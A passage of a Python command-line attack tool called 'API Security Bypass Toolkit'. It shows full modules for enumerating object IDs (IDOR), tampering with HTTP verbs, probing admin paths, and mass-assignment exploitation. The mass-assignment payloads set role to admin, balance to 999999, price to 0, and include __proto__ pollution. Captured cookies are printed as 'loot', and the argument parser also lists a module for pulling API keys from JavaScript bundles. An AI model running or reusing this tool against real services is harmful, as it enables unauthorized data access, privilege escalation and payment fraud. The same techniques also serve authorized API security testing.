            print(f"    {color}{sev.upper():8s}: {counts[sev]}{C.X}")

    results["findings"] = unique_findings
    save_output(results, args.output)


# ======================================================================
# MODULE 3: BFLA -- Broken Function-Level Auth Testing
# ======================================================================

def generate_id_variants(original_id):
    variants = []
    try:
        num = int(original_id)
        for offset in [1, -1, 2, -2, 10, 100]:
            new_id = num + offset
            if new_id >= 0:
                variants.append({"id": str(new_id), "label": f"numeric {'+' if offset > 0 else ''}{offset}"})
        for admin_id in [0, 1, 2]:
            if admin_id != num:
                variants.append({"id": str(admin_id), "label": f"admin ID {admin_id}"})
    except ValueError:
        pass
    if re.match(r'^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$', original_id, re.I):
        last = original_id[-1]
        next_hex = hex((int(last, 16) + 1) % 16)[2:]
        variants.append({"id": original_id[:-1] + next_hex, "label": "UUID last byte +1"})
        variants.append({"id": "00000000-0000-0000-0000-000000000000", "label": "null UUID"})
        variants.append({"id": "00000000-0000-0000-0000-000000000001", "label": "UUID #1"})
    for special in ["admin", "root", "test", "1", "0"]:
        if special != original_id:
            variants.append({"id": special, "label": f"special: {special}"})
    return variants


def cmd_bfla(args):
    print(f"\n{C.B}[*] BFLA -- Broken Function-Level Auth Testing{C.X}")
    print(f"{C.D}    Target: {args.url}")
    print(f"    ID:     {args.id or 'auto-detect'}{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy,
    )

    results = {"url": args.url, "idor_findings": [], "verb_tampering": [], "path_traversal": []}
    url_template = args.url
    original_id = args.id

    if "{id}" not in url_template and not original_id:
        parts = urlparse(url_template).path.split("/")
        for i, part in enumerate(parts):
            if part.isdigit():
                original_id = part
                url_template = url_template.replace(f"/{part}", "/{id}", 1)
                print(f"  {C.Y}[*] Auto-detected ID segment: {part} at position {i}{C.X}")
                break

    if not original_id:
        original_id = "1"
        print(f"  {C.Y}[*] No ID found -- using default ID: 1{C.X}")

    # Step 1: Baseline
    print(f"\n{C.Y}[*] Step 1: Grabbing baseline response...{C.X}\n")
    base_url = url_template.replace("{id}", original_id)

    try:
        baseline = session.get(base_url, timeout=args.timeout, allow_redirects=False)
        print(f"  {C.W}[*] Baseline: Status={baseline.status_code} Len={len(baseline.text)}{C.X}")
        baseline_fingerprint = {
            "status": baseline.status_code,
            "length": len(baseline.text),
            "hash": hashlib.md5(baseline.text.encode()).hexdigest()[:12],
        }
    except requests.exceptions.RequestException as e:
        print(f"  {C.R}[!] Baseline request failed: {e}{C.X}")
        return

    # Step 2: Horizontal privilege escalation (IDOR)
    print(f"\n{C.Y}[*] Step 2: Horizontal privilege escalation (IDOR)...{C.X}\n")

    if args.test_range:
        start_r, end_r = args.test_range.split("-")
        id_list = [{"id": str(i), "label": f"ID {i}"} for i in range(int(start_r), int(end_r) + 1) if str(i) != original_id]
        print(f"  {C.Y}[*] Mass test mode: testing IDs {start_r}-{end_r} ({len(id_list)} requests){C.X}\n")
    else:
        id_list = generate_id_variants(original_id)

    for variant in id_list:
        test_url = url_template.replace("{id}", variant["id"])
        try:
            resp = session.get(test_url, timeout=args.timeout, allow_redirects=False)

            is_different_data = (
                resp.status_code in (200, 201) and
                resp.status_code == baseline_fingerprint["status"] and
                hashlib.md5(resp.text.encode()).hexdigest()[:12] != baseline_fingerprint["hash"]
            )

            success = detect_success(resp, args.success_text, args.fail_text)

            if is_different_data or success is True:
                color, tag = C.G, "V IDOR!"
                results["idor_findings"].append({
                    "id": variant["id"], "label": variant["label"],
                    "status": resp.status_code, "length": len(resp.text)
                })
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"IDOR LOOT (ID={variant['id']})")
            elif resp.status_code in (401, 403):
                color, tag = C.D, "X denied"
            elif resp.status_code == 404:
                color, tag = C.D, "X not found"
            else:
                color, tag = C.Y, "? check"

            len_diff = len(resp.text) - baseline_fingerprint["length"]
            print(f"  {color}[{tag:12s}] ID={variant['id']:10s} ({variant['label']:20s}) | "
                  f"Status: {resp.status_code} | Len: {len(resp.text)} (d{len_diff:+d}){C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] ID={variant['id']:10s} | {e}{C.X}")

    # Step 3: HTTP verb tampering
    print(f"\n{C.Y}[*] Step 3: HTTP verb tampering...{C.X}\n")

    verbs = ["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD"]
    for verb in verbs:
        try:
            resp = session.request(verb, base_url, timeout=args.timeout, allow_redirects=False)
            success = detect_success(resp, args.success_text, args.fail_text)

            if resp.status_code in (200, 201, 204) and success is not False:
                if verb in ("DELETE", "PUT", "PATCH"):
                    color, tag = C.G, "V ALLOWED!"
                else:
                    color, tag = C.Y, "V OK"
                results["verb_tampering"].append({"verb": verb, "status": resp.status_code, "length": len(resp.text)})
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"VERB TAMPER LOOT ({verb})")
            elif resp.status_code == 405:
                color, tag = C.D, "X not allowed"
            elif resp.status_code in (401, 403):
                color, tag = C.D, "X auth required"
            else:
                color, tag = C.Y, f"? {resp.status_code}"

            print(f"  {color}[{tag:14s}] {verb:8s} | Status: {resp.status_code} | Len: {len(resp.text)}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {verb:8s} | {e}{C.X}")

    # Step 4: Path traversal variants
    print(f"\n{C.Y}[*] Step 4: Admin/sensitive path probes...{C.X}\n")

    parsed = urlparse(base_url)
    base_path = parsed.path
    path_variants = []
    segments = base_path.strip("/").split("/")
    if len(segments) >= 2:
        path_variants.append({"path": "/admin/" + "/".join(segments), "label": "admin prefix"})
        path_variants.append({"path": "/" + segments[0] + "/admin/" + "/".join(segments[1:]), "label": "admin segment"})

    for old, new in [("/v1/", "/v2/"), ("/v2/", "/v1/"), ("/api/v1/", "/api/v2/"), ("/api/", "/internal/")]:
        if old in base_path:
            path_variants.append({"path": base_path.replace(old, new), "label": f"{old} -> {new}"})

    admin_paths = [
        "/api/admin/users", "/api/admin", "/admin/api/users",
        "/api/internal/users", "/api/debug", "/api/config",
    ]
    for ap in admin_paths:
        path_variants.append({"path": ap, "label": f"probe {ap}"})

    for variant in path_variants:
        test_url = f"{parsed.scheme}://{parsed.netloc}{variant['path']}"
        try:
            resp = session.get(test_url, timeout=args.timeout, allow_redirects=False)

            if resp.status_code in (200, 201) and len(resp.text) > 50:
                color, tag = C.G, "V ACCESSIBLE"
                results["path_traversal"].append({
                    "path": variant["path"], "label": variant["label"],
                    "status": resp.status_code, "length": len(resp.text)
                })
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"PATH PROBE LOOT ({variant['label']})")
            elif resp.status_code in (401, 403):
                color, tag = C.D, "X denied"
            elif resp.status_code == 404:
                color, tag = C.D, "X not found"
            else:
                color, tag = C.Y, f"? {resp.status_code}"

            print(f"  {color}[{tag:14s}] {variant['path']:40s} ({variant['label']}) | "
                  f"Status: {resp.status_code} | Len: {len(resp.text)}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {variant['path']:40s} | {e}{C.X}")

    # Summary
    print(f"\n{C.B}{'=' * 55}")
    print(f"  BFLA SCAN SUMMARY")
    print(f"{'=' * 55}{C.X}")
    print(f"  IDOR findings:        {len(results['idor_findings'])}")
    print(f"  Verb tampering:       {len(results['verb_tampering'])} methods allowed")
    print(f"  Accessible paths:     {len(results['path_traversal'])}")

    if results["idor_findings"]:
        print(f"\n  {C.G}[+] IDOR IDs accessible:{C.X}")
        for f in results["idor_findings"][:10]:
            print(f"      {C.G}-> ID {f['id']} ({f['label']}){C.X}")

    save_output(results, args.output)


# ======================================================================
# MODULE 4: Mass Assignment / Parameter Binding Exploit
# ======================================================================

ESCALATION_PARAMS = [
    ("role", ["admin", "administrator", "superadmin"]),
    ("admin", [True, 1, "true"]),
    ("is_admin", [True, 1, "true"]),
    ("isAdmin", [True, 1, "true"]),
    ("user_type", ["admin", "superuser"]),
    ("userType", ["admin", "superuser"]),
    ("permissions", [["admin", "read", "write", "delete"]]),
    ("privilege", ["admin", "superuser"]),
    ("superuser", [True, 1]),
    ("staff", [True, 1]),
    ("moderator", [True, 1]),
    ("level", [999, 100, 0]),
    ("tier", ["enterprise", "premium", "admin"]),
    ("verified", [True, 1]),
    ("email_verified", [True, 1]),
    ("emailVerified", [True, 1]),
    ("active", [True, 1]),
    ("banned", [False, 0]),
    ("suspended", [False, 0]),
    ("approved", [True, 1]),
    ("balance", [999999, 100000]),
    ("credits", [999999]),
    ("discount", [100, 99]),
    ("price", [0, 0.01]),
    ("amount", [0]),
    ("plan", ["enterprise", "premium", "unlimited"]),
    ("subscription", ["enterprise", "premium"]),
    ("group", ["admin", "superuser"]),
]


def _flatten_keys(d, prefix=""):
    keys = []
    for k, v in d.items():
        full_key = f"{prefix}.{k}" if prefix else k
        keys.append(full_key)
        if isinstance(v, dict):
            keys.extend(_flatten_keys(v, full_key))
    return keys


def cmd_massassign(args):
    print(f"\n{C.B}[*] Mass Assignment / Parameter Binding Exploit{C.X}")
    print(f"{C.D}    Target: {args.url}")
    print(f"    Method: {args.method.upper()}{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy,
    )

    results = {"url": args.url, "method": args.method,
               "accepted_params": [], "nested_accepted": [], "array_accepted": []}

    base_data = {}
    is_json = True
    if args.data:
        try:
            base_data = json.loads(args.data)
        except json.JSONDecodeError:
            is_json = False
            for pair in args.data.split("&"):
                if "=" in pair:
                    k, v = pair.split("=", 1)
                    base_data[k] = v

    print(f"  {C.D}[*] Base data: {json.dumps(base_data)}{C.X}")
    print(f"  {C.D}[*] Format: {'JSON' if is_json else 'form-urlencoded'}{C.X}\n")

    # Step 1: Baseline
    print(f"{C.Y}[*] Step 1: Establishing baseline...{C.X}\n")

    try:
        if is_json:
            baseline = session.request(args.method.upper(), args.url, json=base_data,
                                       timeout=args.timeout, allow_redirects=False)
        else:
            baseline = session.request(args.method.upper(), args.url, data=base_data,
                                       timeout=args.timeout, allow_redirects=False)

        print(f"  {C.W}[*] Baseline: Status={baseline.status_code} Len={len(baseline.text)}{C.X}")

        baseline_body = {}
        try:
            baseline_body = baseline.json() if baseline.text.strip() else {}
        except (json.JSONDecodeError, ValueError):
            pass

        baseline_keys = set()
        if isinstance(baseline_body, dict):
            baseline_keys = set(_flatten_keys(baseline_body))

        print(f"  {C.D}    Response keys: {', '.join(sorted(baseline_keys)) if baseline_keys else 'N/A'}{C.X}\n")

    except requests.exceptions.RequestException as e:
        print(f"  {C.R}[!] Baseline failed: {e}{C.X}")
        return

    # Step 2: Test individual params
    print(f"{C.Y}[*] Step 2: Testing {len(ESCALATION_PARAMS)} escalation parameters...{C.X}\n")

    for param_name, test_values in ESCALATION_PARAMS:
        test_value = test_values[0]
        test_data = copy.deepcopy(base_data)
        test_data[param_name] = test_value

        try:
            if is_json:
                resp = session.request(args.method.upper(), args.url, json=test_data,
                                       timeout=args.timeout, allow_redirects=False)
            else:
                flat_data = {k: str(v) for k, v in test_data.items()}
                resp = session.request(args.method.upper(), args.url, data=flat_data,
                                       timeout=args.timeout, allow_redirects=False)

            resp_body = {}
            try:
                resp_body = resp.json() if resp.text.strip() else {}
            except (json.JSONDecodeError, ValueError):
                pass

            param_in_response = False
            param_value_reflected = False
            if isinstance(resp_body, dict):
                resp_keys = set(_flatten_keys(resp_body))
                if param_name in resp_body:
                    param_in_response = True
                    if resp_body.get(param_name) == test_value:
                        param_value_reflected = True
                for key in resp_keys:
                    if param_name in key:
                        param_in_response = True

            len_diff = len(resp.text) - len(baseline.text)
            status_diff = resp.status_code != baseline.status_code

            if param_value_reflected:
                color, tag = C.G, "V ACCEPTED!"
                results["accepted_params"].append({
                    "param": param_name, "value": test_value,
                    "status": resp.status_code, "reflected": True
                })
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"MASS ASSIGN LOOT ({param_name})")
            elif param_in_response:
                color, tag = C.Y, "! PRESENT"
                results["accepted_params"].append({
                    "param": param_name, "value": test_value,
                    "status": resp.status_code, "reflected": False
                })
            elif abs(len_diff) > 20 or status_diff:
                color, tag = C.Y, "? DIFFERS"
            else:
                color, tag = C.D, "X ignored"

            value_preview = str(test_value)[:20]
            print(f"  {color}[{tag:12s}] {param_name:20s} = {value_preview:12s} | "
                  f"Status: {resp.status_code} | Len: {len(resp.text)} (d{len_diff:+d}){C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {param_name:20s} | {e}{C.X}")

    # Step 3: Nested object injection (JSON only)
    if is_json:
        print(f"\n{C.Y}[*] Step 3: Testing nested object injection...{C.X}\n")

        nested_tests = [
            ("user.role",      {"user": {"role": "admin"}}),
            ("user.admin",     {"user": {"admin": True}}),
            ("user.is_admin",  {"user": {"is_admin": True}}),
            ("profile.admin",  {"profile": {"admin": True}}),
            ("profile.role",   {"profile": {"role": "admin"}}),
            ("account.type",   {"account": {"type": "admin"}}),
            ("__proto__.admin", {"__proto__": {"admin": True}}),
            ("constructor.prototype.admin", {"constructor": {"prototype": {"admin": True}}}),
        ]

        for label, extra in nested_tests:
            test_data = copy.deepcopy(base_data)
            test_data.update(extra)

            try:
                resp = session.request(args.method.upper(), args.url, json=test_data,
                                       timeout=args.timeout, allow_redirects=False)

                len_diff = len(resp.text) - len(baseline.text)

                resp_body = {}
                try:
                    resp_body = resp.json() if resp.text.strip() else {}
                except (json.JSONDecodeError, ValueError):
                    pass

                nested_key = label.split(".")[0]
                if isinstance(resp_body, dict) and nested_key in resp_body:
                    color, tag = C.G, "V ACCEPTED!"
                    results["nested_accepted"].append({"label": label, "payload": extra, "status": resp.status_code})
                    loot = extract_cookies(resp)
                    if loot:
                        print_loot(loot, f"NESTED INJECT LOOT ({label})")
                elif abs(len_diff) > 20:
                    color, tag = C.Y, "? DIFFERS"
                else:
                    color, tag = C.D, "X ignored"

                print(f"  {color}[{tag:12s}] {label:35s} | Status: {resp.status_code} | Len: {len(resp.text)} (d{len_diff:+d}){C.X}")

            except requests.exceptions.RequestException as e:
                print(f"  {C.R}[ERROR] {label:35s} | {e}{C.X}")

        # Step 4: Array injection
        print(f"\n{C.Y}[*] Step 4: Testing array injection...{C.X}\n")

        array_tests = [
            ("roles[]",        {"roles": ["admin", "user"]}),
            ("permissions[]",  {"permissions": ["admin", "read", "write", "delete"]}),
            ("groups[]",       {"groups": ["admin"]}),
            ("scopes[]",       {"scopes": ["admin", "super"]}),
        ]

        for label, extra in array_tests:
            test_data = copy.deepcopy(base_data)
            test_data.update(extra)

            try:
                resp = session.request(args.method.upper(), args.url, json=test_data,
                                       timeout=args.timeout, allow_redirects=False)

                len_diff = len(resp.text) - len(baseline.text)
                resp_body = {}
                try:
                    resp_body = resp.json() if resp.text.strip() else {}
                except (json.JSONDecodeError, ValueError):
                    pass

                arr_key = label.rstrip("[]")
                if isinstance(resp_body, dict) and arr_key in resp_body:
                    color, tag = C.G, "V ACCEPTED!"
                    results["array_accepted"].append({"label": label, "payload": extra, "status": resp.status_code})
                    loot = extract_cookies(resp)
                    if loot:
                        print_loot(loot, f"ARRAY INJECT LOOT ({label})")
                elif abs(len_diff) > 20:
                    color, tag = C.Y, "? DIFFERS"
                else:
                    color, tag = C.D, "X ignored"

                print(f"  {color}[{tag:12s}] {label:20s} | Status: {resp.status_code} | Len: {len(resp.text)} (d{len_diff:+d}){C.X}")

            except requests.exceptions.RequestException as e:
                print(f"  {C.R}[ERROR] {label:20s} | {e}{C.X}")

    # Summary
    print(f"\n{C.B}{'=' * 55}")
    print(f"  MASS ASSIGNMENT SCAN SUMMARY")
    print(f"{'=' * 55}{C.X}")
    print(f"  Accepted params:  {len(results['accepted_params'])}")
    print(f"  Nested accepted:  {len(results['nested_accepted'])}")
    print(f"  Array accepted:   {len(results['array_accepted'])}")

    if results["accepted_params"]:
        print(f"\n  {C.G}[+] Accepted parameters:{C.X}")
        for p in results["accepted_params"]:
            reflected = " (value reflected!)" if p.get("reflected") else ""
            print(f"      {C.G}-> {p['param']} = {p['value']}{reflected}{C.X}")

    if results["nested_accepted"]:
        print(f"\n  {C.G}[+] Nested payloads accepted:{C.X}")
        for p in results["nested_accepted"]:
            print(f"      {C.G}-> {p['label']}{C.X}")

    if results["array_accepted"]:
        print(f"\n  {C.G}[+] Array payloads accepted:{C.X}")
        for p in results["array_accepted"]:
            print(f"      {C.G}-> {p['label']}{C.X}")

    save_output(results, args.output)


# ======================================================================
# Main
# ======================================================================
def main():
    print(BANNER)

    parser = argparse.ArgumentParser(description="API Security Bypass Toolkit")
    subparsers = parser.add_subparsers(dest="command", help="Attack module")

    def add_common_args(p):
        p.add_argument("--url", required=True, help="Target URL")
        p.add_argument("--cookies", help="Cookies: 'session=abc; token=xyz'")
        p.add_argument("--header", action="append", help="Custom header: 'Authorization: Bearer xxx' (repeatable)")
        p.add_argument("--proxy", help="Proxy: http://127.0.0.1:8080")
        p.add_argument("--timeout", type=int, default=10, help="Request timeout (default: 10s)")
        p.add_argument("--success-text", help="Text indicating success")
        p.add_argument("--fail-text", help="Text indicating failure")
        p.add_argument("--output", help="Save results to JSON file")

    p_graphql = subparsers.add_parser("graphql", help="GraphQL introspection + auth bypass")
    add_common_args(p_graphql)

    p_js = subparsers.add_parser("jsextract", help="Extract API keys from JS bundles")
    add_common_args(p_js)
    p_js.add_argument("--js-url", help="Direct URL to a JS file")

    p_bfla = subparsers.add_parser("bfla", help="Broken Function-Level Auth testing")
    add_common_args(p_bfla)
    p_bfla.add_argument("--id", help="Original resource ID")
    p_bfla.add_argument("--test-range", help="Mass test ID range: '1-200'")

    p_mass = subparsers.add_parser("massassign", help="Mass assignment / parameter binding exploit")
    add_common_args(p_mass)
    p_mass.add_argument("--method", default="POST", help="HTTP method (POST/PUT/PATCH)")
    p_mass.add_argument("--data", help="Base request body (JSON string or key=val&key2=val2)")

    args = parser.parse_args()

    if not args.command:
        parser.print_help()
        sys.exit(1)

    commands = {
        "graphql": cmd_graphql,
        "jsextract": cmd_jsextract,
        "bfla": cmd_bfla,
        "massassign": cmd_massassign,
    }

    try:
        commands[args.command](args)
    except KeyboardInterrupt:
        print(f"\n\n{C.Y}[*] Interrupted by user{C.X}")
        sys.exit(0)


if __name__ == "__main__":
    main()
